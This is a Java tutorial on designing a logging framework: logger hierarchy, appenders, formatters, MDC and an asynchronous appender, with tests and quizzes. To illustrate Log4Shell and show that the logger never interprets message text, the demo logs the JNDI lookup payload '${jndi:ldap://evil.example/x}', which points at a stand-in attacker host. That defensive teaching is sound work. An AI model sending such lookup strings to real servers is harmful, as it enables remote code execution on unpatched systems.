---
summary: Designing a logging framework is a compact tour of good object-oriented design — a facade, strategies for formatting, decorators for asynchronous output, and a hierarchy of loggers that inherit settings by name. You will build a working one in Java, learn why real libraries such as Logback and Log4j look the way they do, and handle the performance and safety problems interviewers ask about.
difficulty: intermediate
minutes: 55
objectives:
  - Design the classes of a logging framework (logger, event, appender, formatter, context) and explain the job of each
  - Implement level inheritance and additivity through a dotted-name logger hierarchy
  - Avoid paying for disabled log statements with level checks, parameterised messages and suppliers
  - Build an asynchronous appender as a decorator with a bounded queue, and choose what happens when the queue is full
  - Explain the thread-safety, ordering and security concerns of logging, including why a logger must never interpret message text
---

## Introduction

Every running program needs to tell its operators what it is doing: a request arrived, a payment was declined, a disk is nearly full. Printing with `System.out.println` works for a script, but a real service needs more. Messages need a **severity**, so that operators can show only problems in production and everything during debugging. They need **context** — which request, which user, which thread. They need to go to **several destinations** at once: the console, a file that rotates every day, a log-collection system. And all of this must cost almost nothing when a message is turned off, because a busy service may reach millions of log statements a minute.

A **logging framework** provides that. Application code calls a small API — `log.info("order {} placed", id)` — and the framework decides whether the message is enabled, builds an event, formats it and writes it wherever configuration says. Java developers use one every day: SLF4J as the API with Logback or Log4j 2 behind it (see [[c6-logging-facade-backend]]).

"Design a logging framework" is a popular low-level design question because the domain is familiar and the good design is not obvious. It rewards separating **what** is logged (the event) from **where** it goes (appenders) and **how** it looks (formatters); it has a neat hierarchy problem (how does `com.shop.cart` inherit settings from `com.shop`?); and it has real performance and concurrency questions (what happens when the disk is slow and a thousand threads are logging?). This lesson builds a working framework in one Java file using the method from [[d3-parking-lot]].

## Before you start

- **Interfaces and polymorphism** — appenders and formatters are interfaces. See [[c1-interfaces]].
- **Strategy and Decorator** — formatters are strategies; the async appender decorates another appender. See [[d2-strategy]] and [[d2-decorator]].
- **Facade** — the `Logger` hides the machinery behind four methods. See [[d2-facade]].
- **`ThreadLocal`** — per-thread context. See [[c3-threadlocal]].
- **Blocking queues and producer–consumer** — the asynchronous appender is one. See [[c3-blockingqueue]] and [[c3-producer-consumer]].
- **Log levels in practice** — how Spring Boot configures them. See [[c6-log-levels-groups]].

## The intuition: a newsroom

Think of a newsroom. Reporters (application code) file stories with a priority: routine, important, urgent. An editor decides, section by section, which priorities get printed — the sports desk prints everything during a final, the business desk only important stories. Each story then goes to every outlet subscribed to that section: the printed paper, the website, the radio summary. Each outlet has its own **style** — the website adds a timestamp, the radio reads only the headline.

Map that back: the reporter's call is the `Logger` API; the priority is the **level**; the section is the logger's **name** (`com.shop.payment`); the editor's rules are the **effective level** per section; the outlets are **appenders**; and the house style is the **formatter**. A story filed in "sports.football" also reaches outlets that subscribed to "sports", which is the **hierarchy** with **additivity**.

The analogy breaks on speed. A newsroom can take minutes per story; a logger has microseconds, and a reporter must never be blocked because the printing press is slow. That is the asynchronous appender's job.

## Step 1: Clarify the requirements

| Question | Assumed answer | Why it matters |
|---|---|---|
| Levels? | TRACE, DEBUG, INFO, WARN, ERROR, plus OFF | An ordered enum and a "≥ threshold" check |
| Per-component control? | Yes, by dotted logger name, inherited by children | A logger tree with effective levels |
| Destinations? | Console and file now; network later | An `Appender` interface |
| Formats? | Human-readable text and JSON for log collectors | A `Formatter` interface |
| Context? | Request ID and user ID on every line, without passing them around | A per-thread context map (MDC) |
| Performance? | Disabled statements must be nearly free; slow output must not block requests | Level check first; async appender |
| Concurrency? | Many threads log at once; lines must not interleave | Appender-level locking or a single writer thread |
| Loss tolerance? | Under extreme load, debug and info may be dropped, warnings and errors should not be | A discard policy |

**Functional requirements:** log at a level through a named logger; enable or disable levels per logger with inheritance; write events to one or more appenders with a chosen format; carry per-request context; support asynchronous writing.

**Non-functional requirements:** a disabled call costs a level comparison and nothing else; logging never throws into application code; lines from different threads never mix; output from one thread keeps its order; message text is treated as data only.

## Step 2: Identify the entities

- **Level** — an ordered enum.
- **LogEvent** — an immutable record of one call: time, logger name, level, thread, message, context and an optional exception. Once created it can be handed to other threads safely.
- **Logger** — the facade application code holds. It knows its name, its parent, an optional level and its appenders.
- **LoggerContext** — creates loggers, wires parents by name and holds shared settings such as the clock. Real libraries call this the logger context or logger repository.
- **Appender** — "write this event somewhere". Implementations: `StreamAppender` (console or file stream), `ListAppender` (for tests), `AsyncAppender` (wraps another appender).
- **Formatter** — "turn this event into text". Implementations: `PatternFormatter` and `JsonFormatter`.
- **MDC** (Mapped Diagnostic Context) — a per-thread map whose contents are copied into every event.

## Step 3: Assign responsibilities and draw the classes

| Responsibility | Owner | Reason |
|---|---|---|
| Decide if a level is enabled | `Logger.effectiveLevel` | It knows its own level and its parent chain |
| Build the message from a pattern and arguments | `Logger` (after the level check) | So the cost is paid only when enabled |
| Capture time, thread and context | `Logger.log` when building the `LogEvent` | They must be captured on the calling thread, at call time |
| Route to destinations, walking up the tree | `Logger.log` | Additivity is a property of the logger |
| Turn an event into text | `Formatter` | Layout changes independently of destination |
| Write text and keep lines whole | `Appender` | Each destination has its own I/O and locking |
| Decouple callers from slow I/O | `AsyncAppender` | A decorator any appender can be wrapped in |

```mermaid title="Logging framework classes"
classDiagram
    class LoggerContext {
        -loggers: ConcurrentHashMap
        +root: Logger
        +getLogger(name) Logger
    }
    class Logger {
        -name: String
        -parent: Logger
        -level: Level
        -additive: boolean
        -appenders: List
        +info(pattern, args)
        +isEnabled(Level) boolean
        +effectiveLevel() Level
    }
    class LogEvent {
        <<record>>
    }
    class Appender {
        <<interface>>
        +append(LogEvent)
        +close()
    }
    class StreamAppender
    class ListAppender
    class AsyncAppender {
        -delegate: Appender
        -queue: BlockingQueue
    }
    class Formatter {
        <<interface>>
        +format(LogEvent) String
    }
    class PatternFormatter
    class JsonFormatter
    LoggerContext --> Logger
    Logger --> Logger : parent
    Logger --> Appender
    Logger ..> LogEvent : creates
    Appender <|.. StreamAppender
    Appender <|.. ListAppender
    Appender <|.. AsyncAppender
    AsyncAppender --> Appender : delegate
    StreamAppender --> Formatter
    Formatter <|.. PatternFormatter
    Formatter <|.. JsonFormatter
```

What to notice: `AsyncAppender` both *is* an `Appender` and *has* an `Appender`. That is the Decorator shape: any destination becomes asynchronous by wrapping, and the logger cannot tell the difference. And `Formatter` hangs off the appender, not the logger, because the same event may be written as text to the console and as JSON to a file.

## How the hierarchy works

Loggers are named after the classes or packages that use them, and names form a tree by their dots: `com.shop.cart` is a child of `com.shop`, which is a child of `com`, which is a child of the **root** logger. Two rules use that tree.

**Effective level.** A logger may have its own level or none. Its effective level is its own if set, otherwise its parent's effective level, all the way up to the root. So setting `com.shop.payment` to DEBUG turns on debugging for the payment package and everything beneath it, while `com.shop.cart` still inherits INFO from the root.

**Additivity.** When an event is logged, it goes to the logger's own appenders and then to its parent's, and so on to the root. A logger marked **non-additive** stops that climb. That is how an audit log gets its own file without also cluttering the console: give `audit` its own appender and set additivity to false.

```mermaid title="Where events go"
flowchart TB
    ROOT["ROOT: level INFO, console appender"]
    COM["com: no level"]
    SHOP["com.shop: no level"]
    CART["com.shop.cart: no level, effective INFO"]
    PAY["com.shop.payment: level DEBUG"]
    AUDIT["audit: JSON appender, additive false"]
    ROOT --> COM --> SHOP
    SHOP --> CART
    SHOP --> PAY
    ROOT --> AUDIT
```

Read the diagram as "an event climbs upward until it reaches the root or a non-additive logger". An event logged on `com.shop.payment` passes through `com.shop` and `com` (no appenders) and is written by the root's console appender. An event on `audit` is written by the JSON appender and stops.

These two rules are exactly how Logback and Log4j 2 behave, which is why the classic production surprise — every line printed twice — happens: someone added the same appender to a child logger *and* the root without turning additivity off.

## The implementation

All parts sit inside `public class LoggingDemo { ... }`, with imports of `java.io.*`, `java.time.*`, `java.util.*`, `java.util.concurrent.*`, `java.util.concurrent.atomic.*` and `java.util.function.*`.

### Levels, events and context

```java title="LoggingDemo.java (part 1: levels, events and the MDC)"
enum Level { TRACE, DEBUG, INFO, WARN, ERROR, OFF }

record LogEvent(Instant time, String logger, Level level, String thread,
                String message, Map<String, String> mdc, Throwable error) {}

/** Mapped Diagnostic Context: per-thread key/values added to every event. */
static final class MDC {
    private static final ThreadLocal<Map<String, String>> CTX =
            ThreadLocal.withInitial(LinkedHashMap::new);
    static void put(String k, String v) { CTX.get().put(k, v); }
    static void clear() { CTX.remove(); }
    static Map<String, String> copy() { return Map.copyOf(CTX.get()); }
}

/** Replaces each {} with the next argument. Never interprets the text itself. */
static String substitute(String pattern, Object... args) {
    if (args.length == 0) return pattern;
    StringBuilder sb = new StringBuilder();
    int argIndex = 0, from = 0, at;
    while ((at = pattern.indexOf("{}", from)) >= 0 && argIndex < args.length) {
        sb.append(pattern, from, at).append(args[argIndex++]);
        from = at + 2;
    }
    return sb.append(pattern.substring(from)).toString();
}
```

`Level` relies on enum order: TRACE is lowest, OFF highest, and "enabled" means "at or above the threshold", which `compareTo` gives for free.

The **MDC** holds per-thread key/value pairs. A web filter puts `requestId` at the start of a request and clears it at the end; every log line in between carries it without any method passing it along. `copy()` takes an immutable snapshot at the moment of the call, which matters for the asynchronous appender: the event will be formatted later, on another thread, after the request thread may already have cleared or changed its context. Clearing is not optional. Thread pools reuse threads, so a context left behind leaks into the next request served by that thread — see [[c16-mdc-context]].

`substitute` fills `{}` placeholders left to right, the SLF4J convention. It is deliberately dumb: it copies the pattern and inserts `String.valueOf` of each argument. It never looks *inside* the resulting text for anything to evaluate. That property matters for security, as the run shows.

### Formatters and appenders

```java title="LoggingDemo.java (part 2: formatters and appenders)"
interface Formatter { String format(LogEvent e); }

static final class PatternFormatter implements Formatter {
    public String format(LogEvent e) {
        String ctx = e.mdc().isEmpty() ? "" : " " + new TreeMap<>(e.mdc());
        String line = String.format("%s %-5s [%s] %s%s - %s",
                e.time(), e.level(), e.thread(), e.logger(), ctx, e.message());
        if (e.error() != null) line += System.lineSeparator() + "  " + e.error();
        return line;
    }
}

static final class JsonFormatter implements Formatter {
    public String format(LogEvent e) {
        StringBuilder sb = new StringBuilder("{");
        sb.append("\"ts\":\"").append(e.time()).append("\",");
        sb.append("\"level\":\"").append(e.level()).append("\",");
        sb.append("\"logger\":\"").append(esc(e.logger())).append("\",");
        new TreeMap<>(e.mdc()).forEach((k, v) ->
                sb.append('"').append(esc(k)).append("\":\"").append(esc(v)).append("\","));
        sb.append("\"msg\":\"").append(esc(e.message())).append("\"}");
        return sb.toString();
    }
    private static String esc(String s) {
        return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n");
    }
}

interface Appender extends AutoCloseable {
    void append(LogEvent e);
    default void close() {}
}

static final class StreamAppender implements Appender {
    private final PrintStream out;
    private final Formatter formatter;
    private final String prefix;
    StreamAppender(String prefix, PrintStream out, Formatter f) {
        this.prefix = prefix; this.out = out; this.formatter = f;
    }
    // One lock per appender: lines from different threads never interleave.
    public synchronized void append(LogEvent e) { out.println(prefix + formatter.format(e)); }
}

static final class ListAppender implements Appender {
    final List<LogEvent> events = Collections.synchronizedList(new ArrayList<>());
    public void append(LogEvent e) { events.add(e); }
}
```

`StreamAppender.append` is `synchronized`, so a line is printed whole before another thread's line begins. The lock is per appender, which means a slow file appender does not block the console appender — though it does block every thread writing to that file, which motivates the next part.

`JsonFormatter` escapes quotes, backslashes and newlines. Structured logs are parsed by machines, and an unescaped quote in a user-supplied value either breaks the parser or, worse, lets the user inject fake fields. The same reasoning applies to plain-text logs: a message containing a newline can forge what looks like a separate log line, which is why careful pattern formatters escape or replace newlines in messages ([[c16-structured-logging]]).

### The asynchronous appender

```java title="LoggingDemo.java (part 3: the async appender)"
static final class AsyncAppender implements Appender {
    private static final LogEvent POISON = new LogEvent(Instant.EPOCH, "", Level.OFF,
            "", "", Map.of(), null);
    private final Appender delegate;
    private final BlockingQueue<LogEvent> queue;
    private final int discardAt;          // queue size at which low levels are dropped
    private final Thread worker;
    final AtomicInteger dropped = new AtomicInteger();

    AsyncAppender(Appender delegate, int capacity) {
        this.delegate = delegate;
        this.queue = new ArrayBlockingQueue<>(capacity);
        this.discardAt = capacity - capacity / 5;           // 80% full
        this.worker = new Thread(this::drain, "log-writer");
        worker.setDaemon(true);
        worker.start();
    }

    public void append(LogEvent e) {
        if (e.level().compareTo(Level.WARN) < 0 && queue.size() >= discardAt) {
            dropped.incrementAndGet();      // shed DEBUG/INFO first under pressure
            return;
        }
        try {
            queue.put(e);                    // WARN/ERROR wait for space
        } catch (InterruptedException ie) {
            Thread.currentThread().interrupt();
        }
    }

    private void drain() {
        try {
            for (LogEvent e = queue.take(); e != POISON; e = queue.take()) {
                delegate.append(e);
            }
        } catch (InterruptedException ie) {
            Thread.currentThread().interrupt();
        }
    }

    /** Flushes everything queued before returning. */
    public void close() {
        try {
            queue.put(POISON);
            worker.join();
        } catch (InterruptedException ie) {
            Thread.currentThread().interrupt();
        }
    }
}
```

The calling thread does almost nothing: it puts the event on a bounded queue and returns. One background thread, `log-writer`, takes events off the queue and calls the real appender. This is the producer–consumer pattern ([[c3-producer-consumer]]), and because a single writer thread drains a first-in, first-out queue, events reach the destination in the order they were queued.

A bounded queue forces a decision about what happens when it fills up — and it fills up whenever the destination is slower than the producers, such as a disk stall or a network log collector that is down. The policy here follows Logback's `AsyncAppender` defaults: when the queue is at least 80% full, TRACE, DEBUG and INFO events are **dropped** (and counted), while WARN and ERROR events **wait** for space. Losing a debug line is better than stalling the application; losing the error that explains an outage is not.

`close()` puts a **poison pill** — a special marker event — on the queue and waits for the worker to reach it. Everything queued before the pill is written first, so a graceful shutdown loses nothing. A crash, on the other hand, loses whatever is still queued; that is the price of asynchrony.

### Loggers and the context

```java title="LoggingDemo.java (part 4: loggers and the hierarchy)"
static final class Logger {
    final String name;
    final Logger parent;
    private volatile Level level;            // null means "inherit from parent"
    private volatile boolean additive = true;
    private final List<Appender> appenders = new CopyOnWriteArrayList<>();
    private final LoggerContext ctx;

    Logger(String name, Logger parent, LoggerContext ctx) {
        this.name = name; this.parent = parent; this.ctx = ctx;
    }

    void setLevel(Level l) { level = l; }
    void setAdditive(boolean a) { additive = a; }
    void addAppender(Appender a) { appenders.add(a); }

    Level effectiveLevel() {
        for (Logger l = this; l != null; l = l.parent) {
            if (l.level != null) return l.level;
        }
        return Level.INFO;
    }

    boolean isEnabled(Level l) { return l.compareTo(effectiveLevel()) >= 0; }

    void log(Level l, Throwable err, String pattern, Object... args) {
        if (!isEnabled(l)) return;                       // cheap check first
        LogEvent e = new LogEvent(ctx.clock.instant(), name, l,
                Thread.currentThread().getName(), substitute(pattern, args),
                MDC.copy(), err);
        for (Logger lg = this; lg != null; lg = lg.parent) {
            for (Appender a : lg.appenders) a.append(e);
            if (!lg.additive) break;                     // stop climbing
        }
    }

    void debug(String p, Object... a) { log(Level.DEBUG, null, p, a); }
    void info(String p, Object... a) { log(Level.INFO, null, p, a); }
    void warn(String p, Object... a) { log(Level.WARN, null, p, a); }
    void error(String p, Throwable t, Object... a) { log(Level.ERROR, t, p, a); }
    void debug(Supplier<String> msg) {
        if (isEnabled(Level.DEBUG)) log(Level.DEBUG, null, msg.get());
    }
}

static final class LoggerContext {
    final Clock clock;
    final Logger root;
    private final ConcurrentHashMap<String, Logger> loggers = new ConcurrentHashMap<>();

    LoggerContext(Clock clock) {
        this.clock = clock;
        this.root = new Logger("ROOT", null, this);
    }

    /** "com.shop.cart" gets parent "com.shop", which gets parent "com", then ROOT. */
    Logger getLogger(String name) {
        Logger existing = loggers.get(name);
        if (existing != null) return existing;
        int dot = name.lastIndexOf('.');
        Logger parent = dot < 0 ? root : getLogger(name.substring(0, dot));
        return loggers.computeIfAbsent(name, n -> new Logger(n, parent, this));
    }
}
```

The very first line of `log` is the level check. Everything expensive — formatting the message, reading the clock, copying the MDC, allocating the event — happens only after it passes. `effectiveLevel` walks up the parent chain; real libraries cache the result and invalidate the cache when configuration changes, because walking a deep chain on every call adds up.

`level` and `additive` are `volatile` so a configuration change made by one thread (for example, an operator raising a level at runtime through an admin endpoint) is seen by all logging threads. Appender lists are `CopyOnWriteArrayList`: logging reads them constantly and configuration changes them rarely, which is exactly the workload that structure is built for.

`LoggerContext.getLogger` creates the missing ancestors on the way, so `getLogger("com.shop.cart")` also creates `com.shop` and `com`. `computeIfAbsent` on a `ConcurrentHashMap` guarantees that two threads asking for the same name at the same time get the same instance.

The `debug(Supplier<String>)` overload is the second way to avoid paying for disabled messages: the lambda runs only if DEBUG is enabled.

### Running it

```java title="LoggingDemo.java (part 5: scenario and tests)"
static int passed = 0, failed = 0;
static void check(String name, boolean ok) {
    System.out.println((ok ? "PASS " : "FAIL ") + name);
    if (ok) passed++; else failed++;
}

static int expensiveCalls = 0;
static String expensiveDump() { expensiveCalls++; return "cart has 3 items"; }

public static void main(String[] args) throws Exception {
    Clock fixed = Clock.fixed(Instant.parse("2026-12-18T09:30:00Z"), ZoneOffset.UTC);
    LoggerContext ctx = new LoggerContext(fixed);
    ctx.root.setLevel(Level.INFO);
    ctx.root.addAppender(new StreamAppender("console| ", System.out, new PatternFormatter()));

    Logger cart = ctx.getLogger("com.shop.cart");
    Logger payment = ctx.getLogger("com.shop.payment");
    payment.setLevel(Level.DEBUG);
    Logger audit = ctx.getLogger("audit");
    audit.addAppender(new StreamAppender("audit  | ", System.out, new JsonFormatter()));
    audit.setAdditive(false);

    MDC.put("requestId", "r-42");
    cart.debug("not shown: cart inherits INFO from ROOT");
    cart.debug(() -> expensiveDump());
    cart.info("added sku {} qty {}", "BOOK-7", 2);
    payment.debug("charging {} cents", 1999);
    payment.error("card declined", new IllegalStateException("insufficient funds"));
    audit.info("user {} changed email", "u1");
    cart.warn("suspicious input {}", "${jndi:ldap://evil.example/x}");
    MDC.clear();
    cart.info("no request context here");

    System.out.println("levels: cart=" + cart.effectiveLevel()
            + " payment=" + payment.effectiveLevel() + " com=" + ctx.getLogger("com").effectiveLevel());

    // Async appender under pressure: the writer is stuck on the first event.
    CountDownLatch taken = new CountDownLatch(1), release = new CountDownLatch(1);
    ListAppender sink = new ListAppender();
    Appender slow = e -> {
        taken.countDown();
        try { release.await(); } catch (InterruptedException ie) { }
        sink.append(e);
    };
    AsyncAppender async = new AsyncAppender(slow, 5);
    LoggerContext ctx2 = new LoggerContext(fixed);
    ctx2.root.addAppender(async);
    Logger svc = ctx2.getLogger("svc");
    svc.info("event 1");
    taken.await();                                 // writer now holds event 1
    for (int i = 2; i <= 10; i++) svc.info("event {}", i);
    svc.error("event 11 (error)", null);
    release.countDown();
    async.close();
    System.out.println("async wrote: " + sink.events.stream().map(LogEvent::message).toList()
            + ", dropped " + async.dropped.get());

    // Four threads log through one async appender with room to spare.
    ListAppender all = new ListAppender();
    AsyncAppender big = new AsyncAppender(all, 10_000);
    LoggerContext ctx3 = new LoggerContext(fixed);
    ctx3.root.addAppender(big);
    Thread[] ts = new Thread[4];
    for (int t = 0; t < 4; t++) {
        int id = t;
        ts[t] = new Thread(() -> {
            Logger l = ctx3.getLogger("worker." + id);
            for (int i = 0; i < 1000; i++) l.info("w{} line {}", id, i);
        });
        ts[t].start();
    }
    for (Thread t : ts) t.join();
    big.close();

    System.out.println("Tests:");
    check("disabled debug never builds its message", expensiveCalls == 0);
    check("payment overrides to DEBUG", payment.isEnabled(Level.DEBUG));
    check("same name returns same logger", ctx.getLogger("com.shop.cart") == cart);
    check("async kept order and shed 5 INFO events", async.dropped.get() == 5
            && sink.events.size() == 6);
    check("4 threads x 1000 events all written", all.events.size() == 4000);
    boolean inOrder = all.events.stream().filter(e -> e.logger().equals("worker.2"))
            .map(LogEvent::message).toList()
            .equals(java.util.stream.IntStream.range(0, 1000)
                    .mapToObj(i -> "w2 line " + i).toList());
    check("each thread's events stay in order", inOrder);
    System.out.println(passed + " passed, " + failed + " failed");
}
```

```output
console| 2026-12-18T09:30:00Z INFO  [main] com.shop.cart {requestId=r-42} - added sku BOOK-7 qty 2
console| 2026-12-18T09:30:00Z DEBUG [main] com.shop.payment {requestId=r-42} - charging 1999 cents
console| 2026-12-18T09:30:00Z ERROR [main] com.shop.payment {requestId=r-42} - card declined
  java.lang.IllegalStateException: insufficient funds
audit  | {"ts":"2026-12-18T09:30:00Z","level":"INFO","logger":"audit","requestId":"r-42","msg":"user u1 changed email"}
console| 2026-12-18T09:30:00Z WARN  [main] com.shop.cart {requestId=r-42} - suspicious input ${jndi:ldap://evil.example/x}
console| 2026-12-18T09:30:00Z INFO  [main] com.shop.cart - no request context here
levels: cart=INFO payment=DEBUG com=INFO
async wrote: [event 1, event 2, event 3, event 4, event 5, event 11 (error)], dropped 5
Tests:
PASS disabled debug never builds its message
PASS payment overrides to DEBUG
PASS same name returns same logger
PASS async kept order and shed 5 INFO events
PASS 4 threads x 1000 events all written
PASS each thread's events stay in order
6 passed, 0 failed
```

## Dry run: reading the output

| Call | Effective level | Written? | Where | Why |
|---|---|---|---|---|
| `cart.debug("not shown...")` | INFO (from ROOT) | No | — | DEBUG is below INFO |
| `cart.debug(() -> expensiveDump())` | INFO | No | — | The supplier is never called; the test confirms `expensiveCalls == 0` |
| `cart.info("added sku {} qty {}", ...)` | INFO | Yes | console | Event climbs cart → shop → com → ROOT, whose appender writes it |
| `payment.debug("charging {} cents", 1999)` | DEBUG (own) | Yes | console | Its own level overrides the root |
| `payment.error(..., exception)` | DEBUG | Yes | console | The exception is printed under the line |
| `audit.info(...)` | INFO | Yes | audit only, JSON | Non-additive: the climb stops at `audit` |
| `cart.warn("suspicious input {}", "${jndi:...}")` | INFO | Yes | console | The argument is printed literally |
| `cart.info(...)` after `MDC.clear()` | INFO | Yes | console | No `{requestId=...}` in the line |

The asynchronous scenario uses a destination that blocks on its first event, so the queue (capacity 5, discard level at 4 entries) fills predictably. Events 2 to 5 are queued. Events 6 to 10 are INFO and arrive when the queue holds 4, so they are dropped. Event 11 is an ERROR and is queued in the fifth slot. When the destination is released, `close()` drains everything: events 1–5 and 11, in order, with 5 dropped.

The last test runs four threads that log 1,000 lines each through one asynchronous appender. All 4,000 arrive, and each thread's lines arrive in the order that thread wrote them. Lines from *different* threads interleave in an order that depends on scheduling; that is why the test checks per-thread order, not global order.

```quiz
Q: `com.shop` has level WARN, `com.shop.payment` has no level, and ROOT has level DEBUG. Which messages from a logger named `com.shop.payment.refunds` are written?
- [ ] All levels from DEBUG up, because ROOT is DEBUG
- [x] WARN and ERROR only, because the nearest ancestor with a level is `com.shop`
- [ ] Nothing, because `com.shop.payment` has no level
- [ ] INFO and above, the framework default
> The effective level is found by walking up the tree until a logger with an explicit level is found. `com.shop.payment.refunds` and `com.shop.payment` have none, so `com.shop`'s WARN applies. ROOT's DEBUG would only matter if no closer ancestor had a level. A logger without a level inherits; it is not disabled.
```

## Making disabled logging free

A service might execute `log.debug(...)` a million times a minute with DEBUG turned off. If each call builds a string first, that is a million string concatenations, each allocating memory and possibly calling `toString()` on large objects, all thrown away.

| Style | Cost when disabled | Cost when enabled | Notes |
|---|---|---|---|
| `log.debug("cart " + cart)` | Full concatenation and `cart.toString()` | Same | The argument is evaluated before the method is even called |
| `if (log.isEnabled(DEBUG)) log.debug("cart " + cart)` | One level check | Concatenation | Correct but noisy; the classic pre-SLF4J idiom |
| `log.debug("cart {}", cart)` | One level check (plus a small varargs array for some overloads) | Substitution | The SLF4J style; `toString()` runs only if enabled |
| `log.debug(() -> "cart " + expensiveDump())` | One level check and a lambda | Supplier runs | For arguments that are expensive to compute, not just to format |

The parameterised style is the default to teach. A subtle point: `log.debug("total {}", computeTotal())` still calls `computeTotal()` before the logger can check anything, because Java evaluates arguments eagerly. Only a supplier defers the work itself.

```quiz
Q: Which call avoids running `loadOrderHistory(userId)` when DEBUG is disabled?
- [ ] `log.debug("history " + loadOrderHistory(userId))`
- [ ] `log.debug("history {}", loadOrderHistory(userId))`
- [x] `log.debug(() -> "history " + loadOrderHistory(userId))`
- [ ] All three, because the logger checks the level first
> Java evaluates method arguments before calling the method, so in the first two calls `loadOrderHistory` runs before the logger sees anything. The parameterised version only saves the string formatting. A supplier passes code instead of a value, and the logger calls it only when the level is enabled.
```

## Synchronous or asynchronous output

| Design | Caller latency | Ordering | Loss on crash | Behaviour when the destination is slow | Choose this when |
|---|---|---|---|---|---|
| Synchronous appender | Includes the write (micro- to milliseconds; much more if the disk or network stalls) | Exact, per appender | None beyond the OS buffer | Every logging thread slows down with it | Low volume, or logs that must be on disk before continuing (audit) |
| Async, bounded, block when full | Near zero until the queue fills, then same as synchronous | Kept (single writer) | Queued events | Back-pressure: callers wait | You must never lose events and can tolerate stalls |
| Async, bounded, drop low levels when nearly full (this lesson, Logback-like) | Near zero; WARN/ERROR may wait | Kept for written events | Queued events | Debug and info shed; warnings and errors kept | Most services |
| Async, bounded, never block (drop everything when full) | Always near zero | Kept for written events | Queued and dropped events | Silent loss of any level | Latency-critical paths where logging must never wait |
| Async, unbounded | Near zero | Kept | Everything queued, possibly gigabytes | Memory grows until the process dies | Never |

Two numbers make the trade-off concrete. Suppose a service logs 20,000 lines a second at peak, and each event in the queue costs about 500 bytes with its message and MDC copy (an assumption; measure yours). A Logback-style default queue of 256 events holds about 13 milliseconds of traffic, which covers small hiccups and nothing more. A queue of 100,000 events covers 5 seconds of stall and costs about 50 MB of heap. A queue sized for a one-minute outage of a remote log collector would need 1.2 million events, about 600 MB — which is why services usually write to a local file or standard output and let a separate agent ship logs over the network.

```quiz
Q: A service logs 5,000 events per second, and its log collector can be unreachable for up to 30 seconds. Each queued event costs about 400 bytes. How much memory would an in-process queue need to hold everything during an outage, and what is the better design?
- [ ] About 6 MB, so an in-process queue is fine
- [x] About 60 MB for 150,000 events; better to write to a local file or stdout and let a separate shipper retry
- [ ] About 600 MB, so logging must be turned off during outages
- [ ] Nothing, because asynchronous appenders never lose events
> 5,000 × 30 = 150,000 events, and 150,000 × 400 B = 60,000,000 B ≈ 60 MB. That is affordable but fragile: a longer outage or a crash loses everything queued. Writing locally decouples the application from the network entirely; a log shipper reads the file and retries on its own schedule, and the disk is a far bigger buffer than the heap.
```

## Concurrency concerns

**Interleaved lines.** Two threads printing to the same stream without coordination can produce half of one line followed by half of another. Each appender serialises its writes, with a lock (as `StreamAppender` does) or by having a single writer thread (as `AsyncAppender` does).

**Ordering.** With one async appender, events are written in the order they entered the queue. Each thread's own events stay in order; the relative order of two threads' events reflects the moment each reached the queue, which is not necessarily the order of their timestamps. Sorting by timestamp later can reorder events that happened in the same millisecond.

**Context and thread pools.** The MDC is thread-local. Work handed to an executor runs on another thread without the caller's context, so frameworks copy the context into the task on submission. Java's scoped values (see [[c3-scoped-values]]) offer an alternative that is bounded to a block of code and cannot leak.

**Configuration changes while logging.** Levels are `volatile` and appender lists copy-on-write, so a reconfiguration never exposes a half-built list. A real library replaces the whole configuration atomically and stops old appenders after the switch.

**Logging from inside logging.** An appender that itself logs (for example, reporting that its network connection failed) can recurse forever or deadlock on its own lock. Real frameworks write their internal status to a separate channel.

## Failure walkthroughs

**The disk fills up.** A synchronous file appender's write fails. The framework must not throw that failure into the application — a payment must not fail because a log line could not be written — so appenders catch I/O errors, report them once through an internal status channel, and keep going (dropping events) until the disk recovers.

**The log collector is down.** With a network appender inside the process, events pile up in its queue; with the discard policy, INFO goes first, then the queue blocks on WARN and ERROR, and application threads start to wait. This is why the recommended design writes to stdout or a local file and lets an external agent ship logs with its own disk-backed buffer.

**The process crashes.** Whatever is in the async queue is gone. The last few seconds before a crash are exactly the lines you want, which is the argument for making ERROR synchronous or flushing on fatal errors, and for writing critical audit events synchronously to durable storage.

**A message contains attacker-controlled text.** In December 2021, the Log4Shell vulnerability (CVE-2021-44228) showed what happens when a logging library *interprets* message content: Log4j 2 versions before 2.15.0 expanded `${...}` lookups inside log messages, including JNDI lookups that could load remote code, so logging a user-supplied header was enough to compromise a server. The design lesson is general: a logger must treat messages and arguments as inert data. The demo prints `${jndi:ldap://evil.example/x}` exactly as given because `substitute` never evaluates anything.

## Extending the design

| Extension | Where it goes |
|---|---|
| Rolling files (by size or date) | A `RollingFileAppender` with a rolling policy strategy; rename and reopen under the appender's lock |
| Filters (by marker, by MDC value, by regex) | A `Filter` interface checked by the logger or by each appender before writing |
| Sampling noisy messages | A filter that lets through 1 in N events per message pattern ([[c16-log-levels-sampling]]) |
| Configuration from a file and live reload | A configurator that builds a new set of loggers' levels and appenders and swaps it atomically |
| Markers or tags | An extra field on `LogEvent`; filters and formatters read it |
| Caller location (class and line number) | Captured from a stack trace — expensive, so off by default (Logback's async appender does not capture it unless asked) |
| A facade so libraries do not choose the backend | An API module (SLF4J style) with a service-provider lookup that binds to whichever implementation is on the classpath ([[c6-logging-facade-backend]]) |

## In real systems

Java's ecosystem settled on a **facade plus backend** split: libraries log through SLF4J, and the application chooses Logback or Log4j 2 at deployment time. That split is the Facade and Bridge ideas applied to a whole library ecosystem, and it is why a framework design in an interview should start with a small, stable API.

Logback's architecture matches this lesson closely: loggers named by dots with inherited levels and additivity, appenders with encoders and layouts, an `AsyncAppender` with a bounded queue (default 256 events) that drops TRACE, DEBUG and INFO once less than 20% of capacity remains, and an option to never block. Log4j 2 adds fully asynchronous loggers built on a lock-free ring buffer for very high throughput. In containers, the common practice is to log JSON lines to standard output and let the platform collect them; correlation IDs in the MDC tie lines to traces ([[c16-correlation-ids]]).

## Trade-offs and alternatives

| Decision | Choice here | Alternative | When the alternative wins |
|---|---|---|---|
| Configuration scope | Per-logger levels in a name tree | One global level | Tiny programs and scripts |
| Message building | `{}` placeholders and suppliers | String concatenation | Never in hot paths |
| Output path | Async decorator over a stream appender | Synchronous only | Audit logs that must be durable before continuing |
| Full-queue policy | Drop low levels, block high levels | Always block; never block | Always block for compliance logs; never block for latency-critical paths |
| Format | Pluggable formatter per appender | Format fixed in the logger | Never — different destinations need different formats |
| Context | Thread-local MDC copied into events | Pass context as parameters | Reactive or heavily asynchronous code where threads change constantly |
